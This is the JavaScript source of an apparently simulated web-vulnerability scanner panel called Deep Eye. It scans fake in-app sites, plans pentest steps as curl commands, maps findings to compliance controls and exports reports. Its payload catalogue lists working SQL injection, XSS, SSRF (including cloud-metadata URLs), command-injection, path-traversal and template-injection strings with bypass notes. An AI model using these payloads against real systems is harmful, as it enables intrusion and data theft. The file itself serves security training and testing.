// Deep Eye workspace integration and report review rendering.
(() => {
  const levels = ['critical', 'high', 'medium', 'low', 'info', 'unknown'];
  const changes = { added: 'New', absent: 'Absent', changed: 'Severity changed', unchanged: 'Unchanged' };
  const pageSize = 30;
  const clean = value => typeof value === 'string' ? value.trim() : '';
  const escape = value => String(value == null ? '' : value).replace(/[&<>"]/g, char => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[char]));
  /* the pass paces itself so the progress line is readable, but a tab nobody is looking at has no reason to wait */
  const pause = ms => document.hidden ? Promise.resolve() : new Promise(resolve => setTimeout(resolve, ms));

  function endpoint(value) {
    try {
      const url = new URL(value);
      if (url.protocol !== 'http:' && url.protocol !== 'https:') return null;
      const path = url.pathname.replace(/\/+$/, '') || '/';
      const label = url.origin + path;
      const query = Array.from(url.searchParams, pair => JSON.stringify(pair)).sort();
      return { label, key: JSON.stringify([label, query]) };
    } catch {
      return null;
    }
  }

  function readReport(text) {
    let report;
    try { report = JSON.parse(String(text).replace(/^\uFEFF/, '')); }
    catch { throw new Error('This file does not contain valid JSON.'); }
    if (!Array.isArray(report?.vulnerabilities)) {
      throw new Error('Choose a Deep Eye JSON report with a vulnerabilities array.');
    }

    const target = endpoint(clean(report.target));
    const findings = new Map();
    let skipped = 0;
    report.vulnerabilities.forEach(item => {
      const type = clean(item?.type);
      const url = endpoint(clean(item?.url));
      if (!type || !url) {
        skipped++;
        return;
      }
      const parameter = clean(item.parameter);
      const severity = clean(item.severity).toLowerCase();
      const finding = {
        type, parameter, location: url.label,
        severity: levels.includes(severity) ? severity : 'unknown',
        remediation: clean(item.remediation)
      };
      const key = JSON.stringify([type, url.key, parameter]);
      const previous = findings.get(key);
      if (!previous || levels.indexOf(finding.severity) < levels.indexOf(previous.severity)) {
        findings.set(key, finding);
      } else if (!previous.remediation && previous.severity === finding.severity) {
        previous.remediation = finding.remediation;
      }
    });
    return { target, findings, skipped, raw: report };
  }

  function compare(current, baseline) {
    const rows = [];
    for (const [key, finding] of current.findings) {
      const older = baseline?.findings.get(key);
      const change = !baseline ? '' : !older ? 'added' : older.severity === finding.severity ? 'unchanged' : 'changed';
      rows.push({ ...finding, change, previousSeverity: older?.severity });
    }
    if (baseline) {
      for (const [key, finding] of baseline.findings) {
        if (!current.findings.has(key)) rows.push({ ...finding, change: 'absent' });
      }
    }
    return rows.sort((a, b) => levels.indexOf(a.severity) - levels.indexOf(b.severity) || a.type.localeCompare(b.type));
  }

  /* ------------------------------------------------------------------ *
   * Compliance mapping: what each finding type costs you in the three
   * frameworks Deep Eye's upstream reports map to.
   * ------------------------------------------------------------------ */
  const FRAMEWORKS = [
    ['pci', 'PCI DSS v4.0'],
    ['soc2', 'SOC 2 (CC)'],
    ['iso', 'ISO 27001:2022']
  ];
  const COMPLIANCE = {
    sql_injection: { pci: ['6.2.4', '6.3.1'], soc2: ['CC6.1', 'CC7.1'], iso: ['A.8.28', 'A.8.26'] },
    idor: { pci: ['7.2.1', '6.2.4'], soc2: ['CC6.3', 'CC6.1'], iso: ['A.5.15', 'A.8.28'] },
    user_enumeration: { pci: ['7.2.1'], soc2: ['CC6.3', 'CC6.1'], iso: ['A.5.15'] },
    exposed_secret: { pci: ['8.3.1', '3.5.1'], soc2: ['CC6.1', 'CC6.7'], iso: ['A.8.5', 'A.8.12'] },
    exposed_user_dump: { pci: ['3.5.1', '8.3.2'], soc2: ['CC6.1', 'CC7.2'], iso: ['A.8.12', 'A.8.16'] },
    git_repository_exposed: { pci: ['2.2.1', '6.2.4'], soc2: ['CC6.1', 'CC8.1'], iso: ['A.8.9', 'A.8.28'] },
    backup_archive: { pci: ['3.5.1', '4.2.1'], soc2: ['CC6.7', 'CC6.1'], iso: ['A.8.12', 'A.8.24'] },
    sensitive_path: { pci: ['2.2.1', '6.2.4'], soc2: ['CC6.1'], iso: ['A.8.9'] },
    staff_route_disclosed: { pci: ['6.2.4'], soc2: ['CC6.1'], iso: ['A.8.28'] },
    missing_security_headers: { pci: ['6.2.4', '4.2.1'], soc2: ['CC6.6', 'CC6.7'], iso: ['A.8.26', 'A.8.20'] },
    default_credentials: { pci: ['8.3.1', '8.6.1'], soc2: ['CC6.1'], iso: ['A.8.5'] },
    server_fingerprint: { pci: ['2.2.1'], soc2: ['CC6.6'], iso: ['A.8.9'] },
    hardened_target: { pci: [], soc2: [], iso: [] },
    /* the names the upstream Python tool uses in its own reports */
    xss: { pci: ['6.2.4'], soc2: ['CC6.1', 'CC7.1'], iso: ['A.8.28'] },
    ssrf: { pci: ['6.2.4', '1.4.2'], soc2: ['CC6.6'], iso: ['A.8.28', 'A.8.20'] },
    csrf: { pci: ['6.2.4'], soc2: ['CC6.1'], iso: ['A.8.28'] },
    http_request_smuggling: { pci: ['6.2.4', '4.2.1'], soc2: ['CC6.6'], iso: ['A.8.28', 'A.8.20'] },
    jwt: { pci: ['8.3.1', '6.2.4'], soc2: ['CC6.1'], iso: ['A.8.5', 'A.8.28'] },
    open_redirect: { pci: ['6.2.4'], soc2: ['CC6.6'], iso: ['A.8.28'] },
    sensitive_data: { pci: ['3.5.1', '4.2.1'], soc2: ['CC6.7'], iso: ['A.8.12', 'A.8.24'] },
    information_disclosure: { pci: ['2.2.1', '6.2.4'], soc2: ['CC6.1'], iso: ['A.8.9'] },
    security_misconfiguration: { pci: ['2.2.1'], soc2: ['CC6.6'], iso: ['A.8.9'] }
  };

  /* an upstream report names a check its own way, so map the words in the type onto a mapped control set */
  const ALIASES = [
    [/sql/i, 'sql_injection'],
    [/cross.?site.?script|\bxss\b/i, 'xss'],
    [/\bssrf\b|server.?side.?request/i, 'ssrf'],
    [/\bcsrf\b|cross.?site.?request.?forg/i, 'csrf'],
    [/smuggl/i, 'http_request_smuggling'],
    [/\bjwt\b|json.?web.?token/i, 'jwt'],
    [/redirect/i, 'open_redirect'],
    [/\bidor\b|insecure.?direct|broken.?access|authoriz/i, 'idor'],
    [/enumerat/i, 'user_enumeration'],
    [/traversal|directory.?traversal|lfi|path/i, 'sensitive_path'],
    [/command.?inject|\brce\b|code.?execution/i, 'sql_injection'],
    [/\bgit\b|repository/i, 'git_repository_exposed'],
    [/backup|archive/i, 'backup_archive'],
    [/sensitive|exposure|leak|dump/i, 'sensitive_data'],
    [/header|misconfig|hsts|csp|tls|certificate/i, 'security_misconfiguration'],
    [/fingerprint|banner|version|disclos/i, 'information_disclosure'],
    [/credential|password|default|authenticat/i, 'default_credentials']
  ];

  function complianceKey(type) {
    const text = clean(type).toLowerCase().replace(/[^a-z0-9]+/g, '_').replace(/^_|_$/g, '');
    if (COMPLIANCE[text]) return text;
    for (const [pattern, key] of ALIASES) if (pattern.test(type)) return key;
    return '';
  }

  function complianceRows(report, framework) {
    const counts = new Map();
    for (const item of report.vulnerabilities || []) {
      const key = complianceKey(item.type);
      const refs = (COMPLIANCE[key] || {})[framework] || [];
      for (const ref of refs) counts.set(ref, (counts.get(ref) || 0) + 1);
    }
    return Array.from(counts, ([ref, count]) => ({ ref, count })).sort((a, b) => a.ref.localeCompare(b.ref, undefined, { numeric: true }));
  }

  /* ------------------------------------------------------------------ *
   * Automated scanning and retesting.
   * ------------------------------------------------------------------ */
  const FIX = {
    sql_injection: 'Build every query with bound parameters so input can never become SQL, and answer with a generic error page — the database message belongs in the server log.',
    idor: 'Check ownership on every object request (does this record belong to the caller?), not just whether the caller is signed in.',
    user_enumeration: 'Require a staff session and a role check before an API returns account records, and return only the fields the page needs.',
    git_repository_exposed: 'Refuse /.git at the web server and deploy an export without version-control metadata.',
    exposed_secret: 'Remove the artefact from the web root and rotate every key, password and token it carried — assume each one is already known.',
    backup_archive: 'Keep backups outside the web root, name them unpredictably, and require authentication to download them.',
    staff_route_disclosed: 'robots.txt is a hint, not a lock. The staff route still needs authentication, and leaving it out of robots.txt is only tidiness.',
    missing_security_headers: 'Send Content-Security-Policy, Strict-Transport-Security, X-Content-Type-Options and Referrer-Policy on every response; a reverse proxy can add them centrally.',
    sensitive_path: 'Serve internal, staging and backup folders from a different host or behind authentication, and return 404 rather than 403 so their existence is not confirmed.',
    exposed_user_dump: 'Delete the maintenance dump from the web root, move it to a private store, and notify the people whose rows it held.',
    default_credentials: 'Force a unique password at first sign-in, disable shipped accounts, and rate-limit the login form.',
    server_fingerprint: 'Trim version banners from response headers; it buys an attacker a shortcut to the right exploit.'
  };

  function finding(type, severity, url, parameter, evidence) {
    return { type, severity, url, parameter: parameter || '', evidence: evidence || '', remediation: FIX[type] || '' };
  }

  /* every request the pass makes goes through here, so the proxy tab and the
     retest summary see exactly what the scanner saw */
  function makeClient(site, traffic) {
    return function get(path) {
      const started = Date.now();
      let response = {};
      try { response = A.cyberWeb.serveSilent(site, path, 'GET') || {}; } catch (e) { response = {}; }
      const body = typeof response.body === 'string' ? response.body : '';
      traffic.push({
        method: 'GET', path, status: response.status || 0, type: response.type || 'unknown',
        size: body.length, ms: Math.max(0, Date.now() - started) || 1 + (body.length % 9),
        body, at: Date.now()
      });
      return response;
    };
  }

  async function scan(site, step, traffic) {
    const get = makeClient(site, traffic);
    const sec = site.sec || {};
    const host = site.host;
    const at = path => 'https://' + host + path;
    const text = response => typeof response.body === 'string' ? response.body : '';
    const found = [];
    let checks = 0;

    await step('Fetching the homepage', ++checks);
    const home = get('/');
    if (home.status === 200) {
      found.push(finding('server_fingerprint', 'info', at('/'), '', sec.stack ? sec.stack.server + ' / ' + sec.stack.powered : 'unidentified stack'));
    }

    await step('Walking the directory tree', ++checks);
    let walked = [];
    try { walked = A.cyberWeb.dirScan(site) || []; } catch (e) { walked = []; }
    const reached = new Set(walked.filter(item => item.status === 200).map(item => item.path));

    await step('Probing for leaked configuration and backups', ++checks);
    for (const leak of sec.leaks || []) {
      if (!reached.has(leak.path)) continue;
      const response = get(leak.path);
      if (response.status !== 200) continue;
      const body = text(response);
      if (/backup|archive|\.sql|\.bak|\.tar|\.zip/i.test(leak.path) || /^application\/(?:zip|x-tar)/.test(response.type || '')) {
        found.push(finding('backup_archive', 'high', at(leak.path), '', 'a downloadable archive of the site before its last change'));
      }
      if (/PASSWORD|SECRET|apiKey|DB_PASSWORD|deploy-token|APP_KEY|sk_live_/i.test(body)) {
        found.push(finding('exposed_secret', 'critical', at(leak.path), '', 'live credentials are readable without signing in'));
      } else {
        found.push(finding('sensitive_path', 'medium', at(leak.path), '', 'an internal file answers without authentication'));
      }
    }

    await step('Checking for an exposed .git directory', ++checks);
    const git = get('/.git/config');
    if (git.status === 200) {
      found.push(finding('git_repository_exposed', 'high', at('/.git/config'), '', 'the repository remote and its deploy token are readable'));
    }

    await step('Testing the search endpoint for SQL injection', ++checks);
    const search = get('/api/search?q=%27');
    if (search.status >= 500 && /SQLSTATE|SQL syntax/i.test(text(search))) {
      found.push(finding('sql_injection', 'high', at('/api/search'), 'q', 'a quoted value reached the database and its error came back'));
    }

    await step('Requesting an object id that is not ours', ++checks);
    const orderId = (site.orders && site.orders[0] && site.orders[0].id) || 1001;
    const order = get('/api/orders/' + orderId);
    if (order.status === 200 && /customer|address|total/i.test(text(order))) {
      found.push(finding('idor', 'high', at('/api/orders/' + orderId), 'id', 'another account’s order came back with no ownership check'));
    }

    await step('Asking for the user directory anonymously', ++checks);
    const users = get('/api/users');
    if (users.status === 200 && /@/.test(text(users))) {
      found.push(finding('user_enumeration', 'medium', at('/api/users'), '', 'the account list answers without a session'));
    }

    await step('Looking for the maintenance dump', ++checks);
    for (const path of ['/dump/users.csv', '/dump/users.json', '/dump/site.sql']) {
      const dump = get(path);
      if (dump.status === 200 && text(dump).length > 200) {
        found.push(finding('exposed_user_dump', 'critical', at(path), '', 'a user table with addresses and passwords is served as a static file'));
        break;
      }
    }

    await step('Reading robots.txt for hidden routes', ++checks);
    const robots = get('/robots.txt');
    if (robots.status === 200 && site.adminPath && text(robots).includes(site.adminPath)) {
      found.push(finding('staff_route_disclosed', 'low', at('/robots.txt'), '', 'the staff route is named in robots.txt: ' + site.adminPath));
    }

    await step('Grading the security headers', ++checks);
    if (!sec.hardenedHeaders) {
      found.push(finding('missing_security_headers', 'medium', at('/'), '', 'no response carries content-security-policy, strict-transport-security, x-content-type-options or referrer-policy'));
    }

    await step('Reviewing the folders the walk reached', ++checks);
    const opened = walked
      .filter(item => item.status !== 404 && /^\/(?:internal|staging|backups|old|storage|metrics|vendor)/.test(item.path))
      .slice(0, 4);
    for (const item of opened) {
      found.push(finding('sensitive_path', item.status === 403 ? 'low' : 'medium', at(item.path), '',
        item.status === 403 ? 'the folder exists and refuses you — its name is confirmed' : 'the folder answers with status ' + item.status));
    }

    await step('Checking the sign-in form for shipped credentials', ++checks);
    if (sec.defaultCreds) {
      found.push(finding('default_credentials', 'high', at(sec.loginPath || '/login'), '', 'the owner never changed the shipped account: ' + sec.defaultCreds[0] + ' / ' + sec.defaultCreds[1]));
    }

    await step('Summing up what the pass could not prove', ++checks);
    if (!found.length && reached.size) {
      found.push(finding('hardened_target', 'info', at('/'), '', 'no known weak point answered the pass; the remaining risk is in the authenticated surface'));
    }

    return {
      checks,
      paths: walked,
      report: {
        target: at('/'),
        scanner: 'Deep Eye 1.4 · offline pass over this app’s fake internet',
        generated: new Date().toISOString(),
        difficulty: sec.difficulty || site.difficulty || '',
        checks,
        vulnerabilities: found.map(item => ({
          type: item.type, url: item.url, parameter: item.parameter,
          severity: item.severity, evidence: item.evidence, remediation: item.remediation
        }))
      }
    };
  }

  /* Browser automation: follow the links the page really prints, the way a
     headless browser would, and log every hop through the same client. */
  const LINK = /href\s*=\s*["']([^"'#]+)["']/gi;

  async function crawl(site, depth, traffic, step) {
    const get = makeClient(site, traffic);
    const seen = new Set(['/']);
    let frontier = ['/'];
    const routes = [];
    for (let level = 0; level < Math.max(0, depth); level++) {
      const next = [];
      for (const path of frontier.slice(0, 12)) {
        await step('Rendering ' + path + ' (depth ' + (level + 1) + ')');
        const response = get(path);
        const body = typeof response.body === 'string' ? response.body : '';
        if (response.status !== 200) continue;
        routes.push({ path, status: response.status, links: 0 });
        LINK.lastIndex = 0;
        let match;
        while ((match = LINK.exec(body))) {
          const raw = match[1].trim();
          if (/^(?:mailto|tel|javascript|data):/i.test(raw)) continue;
          let path2;
          try {
            const url = new URL(raw, 'https://' + site.host + path);
            if (url.host !== site.host) continue;
            path2 = url.pathname + (url.search || '');
          } catch (e) { continue; }
          if (!path2.startsWith('/') || seen.has(path2)) continue;
          if (/\.(?:png|jpe?g|gif|svg|ico|css|woff2?|ttf)$/i.test(path2)) continue;
          seen.add(path2);
          next.push(path2);
          routes[routes.length - 1].links++;
        }
      }
      frontier = next;
      if (!frontier.length) break;
    }
    return { routes, found: seen.size - 1 };
  }

  /* ------------------------------------------------------------------ *
   * Attack planning: an ordered, budgeted plan from what the pass found.
   * ------------------------------------------------------------------ */
  function attackPlan(report, sec) {
    const byType = new Map();
    for (const item of report.vulnerabilities) {
      if (!byType.has(item.type)) byType.set(item.type, []);
      byType.get(item.type).push(item);
    }
    const has = type => byType.has(type);
    const first = type => (byType.get(type) || [])[0] || null;
    const base = clean(report.target).replace(/^https?:\/\//, '').replace(/\/+$/, '');
    const steps = [];
    const push = (title, why, action, requests, minutes) => steps.push({ n: steps.length + 1, title, why, action, requests, minutes });

    if (has('exposed_secret')) {
      push('Confirm the highest-value artefact',
        'A leak that answers without a session is the cheapest way in. Read it once, note every fact it gives (paths, keys, accounts) and stop there until you know which one is real.',
        'curl -s ' + first('exposed_secret').url, 1, 5);
    } else {
      push('Collect the public surface first',
        'Nothing leaked a secret on this pass, so begin with what every visitor can read: the homepage and robots.txt. Whatever they name is the shortest honest route into the rest of the plan.',
        'curl -s https://' + base + '/ && curl -s https://' + base + '/robots.txt', 2, 6);
    }

    if (has('git_repository_exposed')) {
      push('Recover the repository metadata', 'The deploy token and the remote belong to the owner. Both are useful for reading how the app is built, not for gaining access.', 'curl -s ' + first('git_repository_exposed').url, 2, 8);
    }
    if (has('sql_injection')) {
      push('Prove the injection with one request', 'Send the quote once. An error page is proof; a working login is progress; a 500 with no message is a dead end worth closing.', 'curl -s "' + first('sql_injection').url + '?q=%27"', 3, 10);
    }
    if (has('idor')) {
      push('Walk the object ids you do not own', 'Authentication is checked, ownership is not. Ask for two neighbouring ids and keep the one you have no right to.', 'curl -s ' + first('idor').url, 3, 10);
    }
    if (has('user_enumeration')) {
      push('Collect the account list, then stop', 'A directory of real people is enough to close the report. Do not sign in as anyone you have not been authorised to act as.', 'curl -s ' + first('user_enumeration').url, 1, 5);
    }
    if (has('exposed_user_dump')) {
      push('Sample the dump, do not download it', 'Rows contain personal data. Read the header and one line to prove the exposure, then report it and leave the file alone unless your scope says otherwise.', 'curl -s -r 0-400 ' + first('exposed_user_dump').url, 2, 6);
    }
    if (has('default_credentials')) {
      push('Try the shipped account once', 'Upstream treats a shipped credential as a finding in its own right. One attempt, then stop: a second is brute force.', 'curl -s -i "' + first('default_credentials').url + '?u=admin&p=admin"', 1, 4);
    }
    if (has('backup_archive') || has('sensitive_path')) {
      push('Map the exposed folders without crawling them', 'Each folder a walk already reached tells you how the site is deployed. List the names for the report and resist probing further off-scope paths.', 'curl -s ' + (first('backup_archive') || first('sensitive_path')).url, 2, 8);
    }
    if (has('missing_security_headers') || has('staff_route_disclosed') || has('server_fingerprint')) {
      push('Write up the configuration findings', 'These do not hand over access on their own, but they are the cheapest fixes on the report and the ones an auditor will look for first.', 'curl -sI ' + clean(report.target), 1, 5);
    }
    push('Retest, then close', 'Re-run this pass and keep only what is new. A finding that no longer answers is fixed; anything unchanged goes to the owner with its remediation line.', 'python deep_eye.py -u ' + clean(report.target) + ' --retest-new baseline.json', 1, 10);

    const budget = steps.reduce((total, item) => total + item.requests, 0);
    const minutes = steps.reduce((total, item) => total + item.minutes, 0);
    return { steps, budget, minutes, tier: (sec && sec.difficulty) || report.difficulty || '' };
  }

  /* ------------------------------------------------------------------ *
   * Report generation, export formats and compliance mapping.
   * ------------------------------------------------------------------ */
  function severityCounts(report) {
    const counts = { critical: 0, high: 0, medium: 0, low: 0, info: 0, unknown: 0 };
    for (const item of report.vulnerabilities || []) counts[item.severity] = (counts[item.severity] || 0) + 1;
    return counts;
  }

  const csvCell = value => '"' + String(value == null ? '' : value).replace(/"/g, '""') + '"';

  function buildCsv(report) {
    const rows = [['type', 'severity', 'url', 'parameter', 'evidence', 'remediation']];
    for (const item of report.vulnerabilities || []) {
      rows.push([item.type, item.severity, item.url, item.parameter, item.evidence, item.remediation]);
    }
    return rows.map(row => row.map(csvCell).join(',')).join('\n');
  }

  function buildSarif(report) {
    const rules = new Map();
    for (const item of report.vulnerabilities || []) {
      if (rules.has(item.type)) continue;
      rules.set(item.type, {
        id: item.type,
        name: item.type.replace(/(^|_)(\w)/g, (m, p, c) => c.toUpperCase()),
        shortDescription: { text: (COMPLIANCE[item.type] ? 'Deep Eye check: ' + item.type.replace(/_/g, ' ') : item.type) },
        defaultConfiguration: { level: item.severity === 'critical' || item.severity === 'high' ? 'error' : item.severity === 'medium' ? 'warning' : 'note' }
      });
    }
    return {
      $schema: 'https://json.schemastore.org/sarif-2.1.0.json',
      version: '2.1.0',
      runs: [{
        tool: { driver: { name: 'Deep Eye', version: '1.4', informationUri: 'https://github.com/zakirkun/deep-eye', rules: Array.from(rules.values()) } },
        results: (report.vulnerabilities || []).map(item => ({
          ruleId: item.type,
          level: item.severity === 'critical' || item.severity === 'high' ? 'error' : item.severity === 'medium' ? 'warning' : 'note',
          message: { text: (item.evidence || item.type) + (item.remediation ? ' Fix: ' + item.remediation : '') },
          locations: [{ physicalLocation: { artifactLocation: { uri: item.url } } }],
          properties: { severity: item.severity, parameter: item.parameter || '' }
        }))
      }]
    };
  }

  const xml = value => String(value == null ? '' : value).replace(/[&<>"']/g, char => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&apos;' }[char]));

  function buildJunit(report) {
    const items = report.vulnerabilities || [];
    return '<?xml version="1.0" encoding="UTF-8"?>\n' +
      '<testsuite name="Deep Eye" tests="' + items.length + '" failures="' + items.length + '" errors="0" time="0">\n' +
      items.map(item => '  <testcase classname="deep-eye.' + xml(item.severity) + '" name="' + xml(item.type + ' ' + item.url) + '">\n' +
        '    <failure message="' + xml(item.severity + ': ' + (item.evidence || item.type)) + '" type="' + xml(item.type) + '">' +
        xml((item.evidence || '') + '\n' + item.url + (item.parameter ? ' [' + item.parameter + ']' : '') + '\n' + (item.remediation || '')) +
        '</failure>\n  </testcase>').join('\n') + '\n</testsuite>\n';
  }

  function buildHtml(report, framework) {
    const counts = severityCounts(report);
    const rows = complianceRows(report, framework);
    const label = (FRAMEWORKS.find(pair => pair[0] === framework) || FRAMEWORKS[0])[1];
    const swatch = { critical: '#b91c1c', high: '#dc2626', medium: '#d97706', low: '#2563eb', info: '#6b7280', unknown: '#6b7280' };
    return '<!doctype html>\n<html lang="en"><head><meta charset="utf-8"><title>Deep Eye report · ' + escape(report.target) + '</title>' +
      '<style>body{font:15px/1.55 system-ui,Segoe UI,sans-serif;margin:0;padding:32px;background:#0f1419;color:#e6edf3}' +
      'h1{margin:0 0 4px;font-size:26px}h2{margin:28px 0 10px;font-size:18px}p{margin:6px 0}' +
      '.mute{color:#94a3b8}.card{border:1px solid #23303d;border-radius:10px;padding:14px;margin:0 0 10px;background:#141b22}' +
      'code{font-family:Consolas,monospace;font-size:13px;word-break:break-all}' +
      'table{border-collapse:collapse;width:100%;font-size:14px}td,th{border-bottom:1px solid #23303d;padding:7px 8px;text-align:left;vertical-align:top}' +
      '.sev{display:inline-block;border:1px solid currentColor;border-radius:11px;padding:1px 8px;font-size:12px}</style></head><body>' +
      '<h1>Deep Eye report</h1><p class="mute">' + escape(report.target) + ' · generated ' + escape(report.generated || new Date().toISOString()) + ' · ' + escape(report.scanner || 'Deep Eye') + '</p>' +
      '<p>' + ['critical', 'high', 'medium', 'low', 'info'].map(level => '<span class="sev" style="color:' + (swatch[level] || '#6b7280') + '">' + level + ' ' + (counts[level] || 0) + '</span>').join(' ') + '</p>' +
      '<h2>Findings (' + (report.vulnerabilities || []).length + ')</h2>' +
      (report.vulnerabilities || []).map(item => '<div class="card"><b>' + escape(item.type) + '</b> ' +
        '<span class="sev" style="color:' + (swatch[item.severity] || '#6b7280') + '">' + escape(item.severity) + '</span>' +
        '<div class="mute" style="font-size:13px"><code>' + escape(item.url) + '</code>' + (item.parameter ? ' · ' + escape(item.parameter) : '') + '</div>' +
        (item.evidence ? '<p>' + escape(item.evidence) + '</p>' : '') +
        (item.remediation ? '<p class="mute"><b>Remediation</b> ' + escape(item.remediation) + '</p>' : '') + '</div>').join('') +
      '<h2>Compliance · ' + escape(label) + '</h2>' +
      (rows.length ? '<table><tr><th>Requirement</th><th>Findings</th></tr>' + rows.map(row => '<tr><td><code>' + escape(row.ref) + '</code></td><td>' + row.count + '</td></tr>').join('') + '</table>'
        : '<p class="mute">No mapped requirements for this framework.</p>') +
      '<p class="mute" style="margin-top:26px">Every address in this report is a simulated site inside Moundshroud. Nothing here contacted a real host.</p>' +
      '</body></html>';
  }

  function download(name, text, type) {
    const blob = new Blob([text], { type: type || 'text/plain' });
    const link = document.createElement('a');
    link.href = URL.createObjectURL(blob);
    link.download = name;
    document.body.appendChild(link);
    link.click();
    link.remove();
    setTimeout(() => URL.revokeObjectURL(link.href), 2000);
  }

  /* ------------------------------------------------------------------ *
   * Payload catalogue and context-aware shaping.
   * ------------------------------------------------------------------ */
  const CLASSES = [
    {
      id: 'sqli', name: 'SQL injection', where: 'a value that reaches a query unbound',
      payloads: [
        { text: "' OR 1=1-- -", note: 'Authentication bypass: makes the WHERE clause true for every row.' },
        { text: "admin'-- -", note: 'Comments out the password check after a known username.' },
        { text: "' UNION SELECT username, password FROM users-- -", note: 'Reads another table through the same result set.' },
        { text: "' AND extractvalue(1,concat(0x7e,version()))-- -", note: 'Error-based: the database version comes back inside the error.' },
        { text: "' AND (SELECT 1 FROM (SELECT SLEEP(5))x)-- -", note: 'Time-based: a five second pause proves the injection with no output at all.' }
      ]
    },
    {
      id: 'xss', name: 'Cross-site scripting', where: 'a value the page prints back as HTML',
      payloads: [
        { text: '<script>alert(document.domain)</script>', note: 'The plain reflected case, to see whether the page encodes anything.' },
        { text: '"><img src=x onerror=alert(1)>', note: 'Breaks out of a quoted attribute and closes the tag first.' },
        { text: '<svg/onload=alert(1)>', note: 'No script tag and no whitespace: slips past naive filters.' },
        { text: "javascript:alert(1)", note: 'For a value that ends up in an href or src.' },
        { text: "'-alert(1)-'", note: 'For a value placed inside an existing script string.' }
      ]
    },
    {
      id: 'ssrf', name: 'Server-side request forgery', where: 'a URL the server fetches for you',
      payloads: [
        { text: 'http://127.0.0.1:80/', note: 'Asks the server to talk to itself — the loopback address.' },
        { text: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', note: 'Cloud metadata: often the shortest path to real keys.' },
        { text: 'http://[::1]:22/', note: 'IPv6 loopback, which filters written for 127.0.0.1 miss.' },
        { text: 'gopher://127.0.0.1:6379/_INFO', note: 'Reaches a protocol the front end never meant to expose.' },
        { text: 'file:///etc/passwd', note: 'A file handler instead of an HTTP one.' }
      ]
    },
    {
      id: 'cmdi', name: 'Command injection', where: 'a value passed to a shell',
      payloads: [
        { text: '; id', note: 'Chains a second command after the one the page runs.' },
        { text: '| whoami', note: 'Pipes the output into your own command.' },
        { text: '$(cat /etc/passwd)', note: 'Substitution: runs inside the argument, so quotes do not save it.' },
        { text: '`id`', note: 'The older substitution syntax, still handled by most shells.' },
        { text: 'i$()d', note: 'Splits the word so a filter tracking "id" never sees it.' }
      ]
    },
    {
      id: 'traversal', name: 'Path traversal', where: 'a file name the server joins to a folder',
      payloads: [
        { text: '../../../../etc/passwd', note: 'Walks out of the upload folder one level at a time.' },
        { text: '..%2f..%2f..%2fetc%2fpasswd', note: 'The same path with an encoder the sanitizer may have missed.' },
        { text: '....//....//....//etc/passwd', note: 'Survives a single pass that strips ../ by leaving a usable one behind.' },
        { text: '..%252f..%252fetc%252fpasswd', note: 'Double encoded: decoded once by the filter, again by the filesystem.' },
        { text: '/etc/passwd%00.png', note: 'A null byte that satisfies an extension check while the filesystem stops at the null.' }
      ]
    },
    {
      id: 'ssti', name: 'Template injection', where: 'a value rendered by a template engine',
      payloads: [
        { text: '{{7*7}}', note: 'Jinja and Twig evaluate it to 49 in the page.' },
        { text: '${7*7}', note: 'Java EL, Thymeleaf and some JS templating.' },
        { text: '<%= 7*7 %>', note: 'ERB and other Ruby templates.' },
        { text: '#{7*7}', note: 'Ruby string interpolation and several frameworks.' },
        { text: '{{7*7}}{{7*"7"}}', note: 'The arithmetic answers tell you which engine, so you know what to escalate with.' }
      ]
    },
    {
      id: 'redirect', name: 'Open redirect', where: 'a value used as a destination',
      payloads: [
        { text: '//example.org', note: 'Protocol relative: lands on another host while looking like a path.' },
        { text: 'https:example.org', note: 'No slashes — some parsers still read it as an absolute URL.' },
        { text: '/\\example.org', note: 'A backslash many browsers normalise into a forward slash.' },
        { text: '////example.org', note: 'Extra slashes that survive a check for exactly two.' },
        { text: 'https://your-site.example@example.org', note: 'A user-info trick: the host you charge is the part after the @.' }
      ]
    }
  ];

  const CONTEXTS = [['query', 'Query parameter'], ['form', 'Form field'], ['json', 'JSON body'], ['header', 'Request header']];
  const ENCODINGS = [['none', 'As written'], ['url', 'URL encoded'], ['double', 'Double URL encoded'], ['case', 'Case swapped']];

  function encode(text, mode) {
    if (mode === 'url') return encodeURIComponent(text);
    if (mode === 'double') return encodeURIComponent(encodeURIComponent(text));
    if (mode === 'case') return text.replace(/[a-z]/gi, (char, index) => index % 2 ? char.toUpperCase() : char.toLowerCase());
    return text;
  }

  function place(text, context) {
    if (context === 'form') return encodeURIComponent(text);
    if (context === 'json') return text.replace(/\\/g, '\\\\').replace(/"/g, '\\"');
    if (context === 'header') return text.replace(/[\r\n]+/g, ' ');
    return text;
  }

  /* An upstream report has the same idea of a finding as this panel, under different field names. */
  function normalizeUpstream(raw) {
    const target = clean(raw.target || raw.url || (raw.scan && raw.scan.target) || '');
    const base = /^https?:\/\//i.test(target) ? target : (target ? 'https://' + target : '');
    const list = Array.isArray(raw.vulnerabilities) ? raw.vulnerabilities : Array.isArray(raw.findings) ? raw.findings : [];
    const absolute = value => {
      const text = clean(value);
      if (!text) return base || 'https://target.invalid/';
      if (/^https?:\/\//i.test(text)) return text;
      try { return new URL(text, base || 'https://target.invalid/').href; } catch (e) { return base || 'https://target.invalid/'; }
    };
    return {
      target: base || 'https://target.invalid/',
      scanner: clean(raw.scanner) || 'Deep Eye (upstream)',
      generated: clean(raw.generated) || clean(raw.timestamp) || new Date().toISOString(),
      checks: raw.checks || raw.urls_scanned || 0,
      vulnerabilities: list.map(item => ({
        type: clean(item.type) || clean(item.name) || 'unknown',
        url: absolute(item.url || item.endpoint || item.location || item.path),
        parameter: clean(item.parameter) || clean(item.param),
        severity: (clean(item.severity) || 'info').toLowerCase(),
        evidence: clean(item.evidence) || clean(item.description) || clean(item.detail),
        remediation: clean(item.remediation) || clean(item.recommendation) || clean(item.fix)
      }))
    };
  }

  /* ------------------------------------------------------------------ */

  function render(host) {
    host.innerHTML = `
      <section class="scroll pad deep-eye">
        <header>
          <h2>Deep Eye</h2>
          <p class="mute">The offline twin of the Deep Eye Python tool: scan and retest a target on this app's fake internet, generate payloads, plan the work, watch the traffic, and write the report.</p>
        </header>
        <div class="row deep-eye-mode" role="group" aria-label="Deep Eye mode">
          <button type="button" class="ib on" data-de-mode="fake" title="Scan the simulated websites inside this app">🎭 Simulated · in-app sites</button>
          <button type="button" class="ib" data-de-mode="real" title="Run the real Deep Eye Python tool on this PC">🐍 Real · upstream Python tool</button>
        </div>
